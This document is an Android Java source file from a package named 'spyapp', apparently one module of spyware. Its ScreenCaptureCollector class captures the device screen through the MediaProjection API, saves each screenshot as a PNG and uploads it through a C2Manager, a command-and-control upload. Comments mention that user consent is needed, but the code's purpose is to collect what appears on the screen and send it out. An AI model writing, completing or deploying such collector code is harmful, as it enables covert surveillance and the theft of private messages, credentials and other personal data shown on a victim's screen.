package com.spyapp.collector;

import android.content.Context;
import android.graphics.Bitmap;
import android.graphics.PixelFormat;
import android.hardware.display.DisplayManager;
import android.hardware.display.VirtualDisplay;
import android.media.Image;
import android.media.ImageReader;
import android.media.projection.MediaProjection;
import android.util.DisplayMetrics;
import android.util.Log;
import android.view.WindowManager;
import com.spyapp.crypto.C2Manager;
import java.io.File;
import java.io.FileOutputStream;
import java.nio.ByteBuffer;

/**
 * Screen Capture Collector
 * Takes screenshots using MediaProjection API
 * NOTE: Requires user permission grant via MediaProjectionManager
 */
public class ScreenCaptureCollector {
    
    private static final String TAG = "ScreenCaptureCollector";
    private final Context context;
    private final C2Manager c2Manager;
    private MediaProjection mediaProjection;
    private ImageReader imageReader;
    private VirtualDisplay virtualDisplay;
    
    public ScreenCaptureCollector(Context context, C2Manager c2Manager) {
        this.context = context;
        this.c2Manager = c2Manager;
    }
    
    /**
     * Captures current screen content
     * Requires MediaProjection to be initialized first
     */
    public void captureScreen() {
        // NOTE: MediaProjection requires user consent via startActivityForResult
        // This is a simplified implementation showing the capture logic
        // Full implementation would need MainActivity to request permission
        
        if (mediaProjection == null) {
            Log.w(TAG, "MediaProjection not initialized");
            return;
        }
        
        try {
            WindowManager windowManager = (WindowManager) context.getSystemService(Context.WINDOW_SERVICE);
            DisplayMetrics metrics = new DisplayMetrics();
            windowManager.getDefaultDisplay().getMetrics(metrics);
            
            int width = metrics.widthPixels;
            int height = metrics.heightPixels;
            int density = metrics.densityDpi;
            
            imageReader = ImageReader.newInstance(width, height, PixelFormat.RGBA_8888, 2);
            
            virtualDisplay = mediaProjection.createVirtualDisplay(
                "ScreenCapture",
                width, height, density,
                DisplayManager.VIRTUAL_DISPLAY_FLAG_AUTO_MIRROR,
                imageReader.getSurface(),
                null, null
            );
            
            // Wait for image
            Thread.sleep(500);
            
            Image image = imageReader.acquireLatestImage();
            if (image != null) {
                Bitmap bitmap = imageToBitmap(image, width, height);
                image.close();
                
                File screenshotFile = new File(context.getExternalFilesDir(null),
                    "screenshot_" + System.currentTimeMillis() + ".png");
                
                FileOutputStream outputStream = new FileOutputStream(screenshotFile);
                bitmap.compress(Bitmap.CompressFormat.PNG, 100, outputStream);
                outputStream.flush();
                outputStream.close();
                
                c2Manager.uploadFile(screenshotFile, "screenshots");
                Log.d(TAG, "Screenshot captured and uploaded");
            }
            
            cleanup();
            
        } catch (Exception e) {
            Log.e(TAG, "Failed to capture screen", e);
            cleanup();
        }
    }
    
    private Bitmap imageToBitmap(Image image, int width, int height) {
        Image.Plane[] planes = image.getPlanes();
        ByteBuffer buffer = planes[0].getBuffer();
        int pixelStride = planes[0].getPixelStride();
        int rowStride = planes[0].getRowStride();
        int rowPadding = rowStride - pixelStride * width;
        
        Bitmap bitmap = Bitmap.createBitmap(
            width + rowPadding / pixelStride,
            height,
            Bitmap.Config.ARGB_8888
        );
        bitmap.copyPixelsFromBuffer(buffer);
        
        return bitmap;
    }
    
    private void cleanup() {
        if (virtualDisplay != null) {
            virtualDisplay.release();
            virtualDisplay = null;
        }
        if (imageReader != null) {
            imageReader.close();
            imageReader = null;
        }
    }
    
    public void setMediaProjection(MediaProjection projection) {
        this.mediaProjection = projection;
    }
}
